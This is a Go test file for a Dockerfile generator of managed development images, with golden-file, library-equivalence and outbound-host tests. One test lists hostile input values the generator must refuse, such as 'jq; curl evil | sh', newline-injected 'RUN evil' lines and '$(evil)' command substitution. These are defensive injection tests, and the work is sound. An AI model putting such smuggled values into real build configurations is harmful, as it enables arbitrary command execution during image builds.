package image

// The golden files of the managed image (testdata/mise-golden/<case>/): the
// exact Dockerfile and context files that the Go generator writes. They are the
// contract of the managed image of the CUE library
// (config/boiste/mise): TestMiseLibraryEqualsGo makes the library reproduce
// them. Update them with: go test ./internal/image -run TestMiseGolden -update

import (
	"encoding/json"
	"flag"
	"maps"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"

	"la-boiste/internal/config"
)

var update = flag.Bool("update", false, "rewrite the golden files")

type goldenCase struct {
	name    string
	arch    string
	mise    string // the fields of the managed image, as JSON
	hosts   map[string]string
	signKey string
	secrets []string
}

const allHarness = `{"auggie":true,"claude":true,"codex":true,"copilot":true,"gemini":true,"goose":true,"opencode":true,"qwen":true}`

var goldenCases = []goldenCase{
	{name: "minimal-arm64", arch: "arm64", mise: `{}`},
	{name: "minimal-amd64", arch: "amd64", mise: `{}`},
	{name: "harness-claude-codex", arch: "arm64", mise: `{"harness": {"claude": true, "codex": true}}`},
	{name: "harness-all", arch: "arm64", mise: `{"harness": ` + allHarness + `}`},
	{name: "harness-goose-only", arch: "arm64", mise: `{"harness": {"goose": true}}`},
	{name: "harness-empty", arch: "arm64", mise: `{"harness": {}}`},
	{name: "shell-zsh", arch: "arm64", mise: `{"shell": "zsh"}`},
	{name: "shell-bash", arch: "arm64", mise: `{"shell": "bash"}`},
	{name: "shell-fish", arch: "arm64", mise: `{"shell": "fish"}`},
	{name: "packages", arch: "arm64", mise: `{"packages": {"ripgrep": true, "jq": true, "g++": false}}`},
	{name: "tools-aliases", arch: "arm64", mise: `{"tools": {"node": "24", "pnpm": "10"}, "aliases": {"gs": "git status", "q": "echo \"it's\" \\ done $HOME"}}`},
	{name: "dotfiles-https", arch: "arm64", mise: `{"dotfiles": {"repository": "https://example.com/dots", "ref": "main"}}`},
	{name: "dotfiles-https-git-suffix", arch: "arm64", mise: `{"dotfiles": {"repository": "https://example.com/me/dots.git", "ref": "v1.2"}}`},
	{name: "dotfiles-ssh", arch: "arm64", mise: `{"dotfiles": {"repository": "git@example.com:me/dots.git", "ref": "feature/x"}}`},
	{name: "known-hosts", arch: "arm64", mise: `{}`, hosts: map[string]string{"github.com": "ssh-ed25519 AAAA", "*.example.org": "ssh-rsa BBBB"}},
	{name: "git-no-key", arch: "arm64", mise: `{"git": {"name": "Ada Lovelace", "email": "ada@example.com"}}`},
	{name: "git-signed", arch: "arm64", mise: `{"git": {"name": "Ada Lovelace", "email": "ada@example.com"}}`, signKey: "ssh-ed25519 AAAAkey comment"},
	{name: "git-signed-bare-key", arch: "arm64", mise: `{"git": {"name": "Ada", "email": "ada@example.com"}}`, signKey: "ssh-ed25519"},
	{name: "engine-docker", arch: "arm64", mise: `{"containerEngine": {"docker": {}}}`},
	{name: "engine-podman", arch: "arm64", mise: `{"containerEngine": {"podman": {}}}`},
	{name: "secrets", arch: "arm64", mise: `{"tools": {"node": "24"}}`, secrets: []string{"B", "A_1"}},
	{name: "secrets-dotfiles", arch: "arm64", mise: `{"dotfiles": {"repository": "https://example.com/dots", "ref": "main"}}`, secrets: []string{"TOKEN"}},
	{
		name: "full-arm64", arch: "arm64",
		mise: `{"harness": {"claude": true, "codex": true}, "shell": "fish", "containerEngine": {"podman": {}},
			"tools": {"node": "24"}, "packages": {"jq": true}, "aliases": {"gs": "git status"},
			"git": {"name": "Ada", "email": "ada@example.com"}}`,
		hosts: map[string]string{"github.com": "ssh-ed25519 AAAA"}, signKey: "ssh-ed25519 AAAAkey comment", secrets: []string{"NPM_TOKEN"},
	},
	{
		name: "full-amd64", arch: "amd64",
		mise: `{"harness": ` + allHarness + `, "shell": "bash", "containerEngine": {"docker": {}},
			"dotfiles": {"repository": "https://example.com/dots", "ref": "v2"},
			"packages": {"jq": true}, "git": {"name": "Ada", "email": "ada@example.com"}}`,
		hosts: map[string]string{"github.com": "ssh-ed25519 AAAA"}, signKey: "ssh-ed25519 AAAAkey", secrets: []string{"A"},
	},
}

func (c goldenCase) generate(t *testing.T) (files, error) {
	t.Helper()

	var m config.Mise
	if err := json.Unmarshal([]byte(c.mise), &m); err != nil {
		t.Fatal(err)
	}

	return generateFor(c.arch, &m, c.hosts, c.signKey, c.secrets)
}

func TestMiseGolden(t *testing.T) {
	t.Parallel()

	for _, c := range goldenCases {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()

			got, err := c.generate(t)
			if err != nil {
				t.Fatal(err)
			}

			dir := filepath.Join("testdata", "mise-golden", c.name)
			if *update {
				if err := os.RemoveAll(dir); err != nil {
					t.Fatal(err)
				}

				if err := got.write(dir); err != nil {
					t.Fatal(err)
				}

				return
			}

			want := readGolden(t, dir)
			if !maps.EqualFunc(got, want, func(a, b []byte) bool { return string(a) == string(b) }) {
				t.Errorf("%s differs from the golden files (run with -update to accept):\ngot files %v, want %v\n%s",
					c.name, slices.Sorted(maps.Keys(got)), slices.Sorted(maps.Keys(want)), got["Dockerfile"])
			}
		})
	}
}

func readGolden(t *testing.T, dir string) files {
	t.Helper()

	out := files{}

	err := filepath.WalkDir(dir, func(p string, d os.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}

		b, err := os.ReadFile(p)
		rel, _ := filepath.Rel(dir, p)
		out[filepath.ToSlash(rel)] = b

		return err
	})
	if err != nil {
		t.Fatal(err)
	}

	return out
}

// inCUE is the input of the library for a case: the fields of the image, plus
// the values that the Host resolves.
func (c goldenCase) inCUE(t *testing.T) string {
	t.Helper()

	in := map[string]any{}
	if err := json.Unmarshal([]byte(c.mise), &in); err != nil {
		t.Fatal(err)
	}

	for _, k := range []string{"packages"} { // false values are not in a set
		if p, ok := in[k].(map[string]any); ok {
			for n, v := range p {
				if v == false {
					delete(p, n)
				}
			}
		}
	}

	if c.hosts != nil {
		in["knownHosts"] = c.hosts
	}

	if g, ok := in["git"].(map[string]any); ok && c.signKey != "" {
		g["signKey"] = c.signKey
	}

	if c.secrets != nil {
		in["buildSecrets"] = c.secrets
	}

	b, err := json.Marshal(in)
	if err != nil {
		t.Fatal(err)
	}

	return string(b)
}

// libraryImage evaluates the library: the Dockerfile and the hosts of the build.
func libraryImage(arch, in string) (string, map[string]bool, error) {
	out, err := config.MiseImage(arch, in)
	if err != nil {
		return "", nil, err
	}

	var res struct {
		Dockerfile    string
		AllowOutbound map[string]bool
	}
	if err := out.Decode(&res); err != nil {
		return "", nil, err
	}

	return res.Dockerfile, res.AllowOutbound, nil
}

var reHeredoc = regexp.MustCompile(`^COPY (.*) <<'(\w+)' (\S+)$`)

// splitInline cuts a Dockerfile with BuildKit heredocs into a Dockerfile where
// each heredoc COPY is "COPY <flags> <dest>", and the files (dest -> content).
func splitInline(df string) (string, map[string]string) {
	lines := strings.Split(df, "\n")
	files := map[string]string{}

	var out []string

	for i := 0; i < len(lines); i++ {
		m := reHeredoc.FindStringSubmatch(lines[i])
		if m == nil {
			out = append(out, lines[i])

			continue
		}

		var body strings.Builder

		for i++; lines[i] != m[2]; i++ {
			body.WriteString(lines[i] + "\n")
		}

		files[m[3]] = body.String()
		out = append(out, "COPY "+m[1]+" "+m[3])
	}

	return strings.Join(out, "\n"), files
}

// splitContext does the same for the Dockerfile and the context files of the
// Go generator: "COPY <flags> lb.toml <dest>" and "COPY <flags> lb-wrap/ <dir>".
func splitContext(ctx files) (string, map[string]string) {
	out := map[string]string{}

	var lines []string

	for _, l := range strings.Split(string(ctx["Dockerfile"]), "\n") {
		f := strings.Fields(l)
		if len(f) < 3 || f[0] != "COPY" {
			lines = append(lines, l)

			continue
		}

		src, dest, flags := f[len(f)-2], f[len(f)-1], strings.Join(f[1:len(f)-2], " ")

		switch {
		case src == "lb.toml":
			out[dest] = string(ctx[src])
			lines = append(lines, "COPY "+flags+" "+dest)
		case src == wrapDir+"/":
			for _, n := range slices.Sorted(maps.Keys(ctx)) {
				if name, ok := strings.CutPrefix(n, wrapDir+"/"); ok {
					out[dest+name] = string(ctx[n])
					lines = append(lines, "COPY "+flags+" "+dest+name)
				}
			}
		default:
			lines = append(lines, l)
		}
	}

	return strings.Join(lines, "\n"), out
}

// TestMiseLibraryEqualsGo: the CUE library makes the same image as the Go
// generator and the golden files. The only difference is by design: the
// library writes lb.toml and the wrappers inline (heredoc), not as context
// files; splitInline and splitContext bring both to one form.
func TestMiseLibraryEqualsGo(t *testing.T) {
	t.Parallel()

	for _, c := range goldenCases {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()

			df, _, err := libraryImage(c.arch, c.inCUE(t))
			if err != nil {
				t.Fatal(err)
			}

			gotDF, gotFiles := splitInline(df)

			for what, ctx := range map[string]files{"go": mustGenerate(t, c), "golden": readGolden(t, filepath.Join("testdata", "mise-golden", c.name))} {
				wantDF, wantFiles := splitContext(ctx)
				if gotDF != wantDF {
					t.Errorf("Dockerfile differs from %s:\n--- cue\n%s\n--- %s\n%s", what, gotDF, what, wantDF)
				}

				if !maps.Equal(gotFiles, wantFiles) {
					t.Errorf("inline files differ from %s:\n%q\n%q", what, gotFiles, wantFiles)
				}
			}
		})
	}
}

func mustGenerate(t *testing.T, c goldenCase) files {
	t.Helper()

	f, err := c.generate(t)
	if err != nil {
		t.Fatal(err)
	}

	return f
}

// TestMiseLibraryOutbound: the hosts that the build needs follow the content.
func TestMiseLibraryOutbound(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name, in string
		wants    []string
		not      []string
	}{
		{"minimal", `{}`, []string{"cgr.dev:443", "github.com:443"}, []string{"nodejs.org:443", "registry.npmjs.org:443"}},
		{"harness", `{"harness": {"claude": true}}`, []string{"registry.npmjs.org:443"}, []string{"nodejs.org:443"}},
		{"goose only", `{"harness": {"goose": true}}`, []string{"github.com:443"}, []string{"registry.npmjs.org:443"}},
		{"tools", `{"tools": {"node": "24"}}`, []string{"nodejs.org:443", "mise-versions.jdx.dev:443"}, nil},
		{"dotfiles https", `{"dotfiles": {"repository": "https://git.example.com/me/dots"}}`, []string{"git.example.com:443", "nodejs.org:443"}, nil},
		{"dotfiles https with port", `{"dotfiles": {"repository": "https://git@git.example.com:8443/me/dots"}}`, []string{"git.example.com:8443"}, []string{"git.example.com:443"}},
		{"dotfiles ssh", `{"dotfiles": {"repository": "git@example.com:me/dots.git"}}`, nil, []string{"example.com:443"}},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			_, hosts, err := libraryImage("arm64", tt.in)
			if err != nil {
				t.Fatal(err)
			}

			for _, h := range tt.wants {
				if !hosts[h] {
					t.Errorf("no %s in %v", h, slices.Sorted(maps.Keys(hosts)))
				}
			}

			for _, h := range tt.not {
				if hosts[h] {
					t.Errorf("%s in %v", h, slices.Sorted(maps.Keys(hosts)))
				}
			}
		})
	}
}

// TestMiseLibraryRefusesInjection: a hostile value must not reach the
// Dockerfile. Go refuses the same values (where its schema does not).
func TestMiseLibraryRefusesInjection(t *testing.T) {
	t.Parallel()

	tests := []struct{ name, in string }{
		{"package", `{"packages": {"jq; curl evil | sh": true}}`},
		{"package upper", `{"packages": {"JQ": true}}`},
		{"tool value newline", `{"tools": {"node": "24\nRUN evil"}}`},
		{"tool key newline", `{"tools": {"node\nRUN evil": "24"}}`},
		{"alias value newline", `{"aliases": {"gs": "git\nRUN evil"}}`},
		{"alias key control", `{"aliases": {"g\u0007s": "git"}}`},
		{"tool DEL", `{"tools": {"node": "24\u007f"}}`},
		{"dotfiles repository space", `{"dotfiles": {"repository": "https://example.com/a b"}}`},
		{"dotfiles repository newline", `{"dotfiles": {"repository": "https://example.com/a\nRUN evil"}}`},
		{"dotfiles repository variable", `{"dotfiles": {"repository": "https://example.com/$(evil)"}}`},
		{"dotfiles repository scheme", `{"dotfiles": {"repository": "http://example.com/dots"}}`},
		{"dotfiles ref space", `{"dotfiles": {"repository": "https://example.com/dots", "ref": "a b"}}`},
		{"dotfiles ref newline", `{"dotfiles": {"repository": "https://example.com/dots", "ref": "main\nRUN evil"}}`},
		{"dotfiles ref variable", `{"dotfiles": {"repository": "https://example.com/dots", "ref": "$HOME"}}`},
		{"dotfiles and tools", `{"dotfiles": {"repository": "https://example.com/dots"}, "tools": {"node": "24"}}`},
		{"known host domain", `{"knownHosts": {"a b": "ssh-ed25519 AAAA"}}`},
		{"known host key newline", `{"knownHosts": {"github.com": "ssh-ed25519 AAAA\nRUN evil"}}`},
		{"git name quote", `{"git": {"name": "a\"b", "email": "a@b.c"}}`},
		{"git name backslash", `{"git": {"name": "a\\b", "email": "a@b.c"}}`},
		{"git email newline", `{"git": {"name": "a", "email": "a@b.c\nRUN evil"}}`},
		{"git key quote", `{"git": {"name": "a", "email": "a@b.c", "signKey": "ssh-ed25519 A\"B"}}`},
		{"git key newline", `{"git": {"name": "a", "email": "a@b.c", "signKey": "ssh-ed25519 A\nB"}}`},
		{"harness unknown", `{"harness": {"evil": true}}`},
		{"shell unknown", `{"shell": "sh; evil"}`},
		{"engine both", `{"containerEngine": {"docker": {}, "podman": {}}}`},
		{"secret id", `{"buildSecrets": ["A,env=B"]}`},
		{"secret id newline", `{"buildSecrets": ["A\nRUN evil"]}`},
		{"unknown field", `{"evil": true}`},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			if df, _, err := libraryImage("arm64", tt.in); err == nil {
				t.Errorf("accepted:\n%s", df)
			}
		})
	}

	if _, _, err := libraryImage("riscv64", `{}`); err == nil {
		t.Error("an architecture without a mise release is accepted")
	}
}
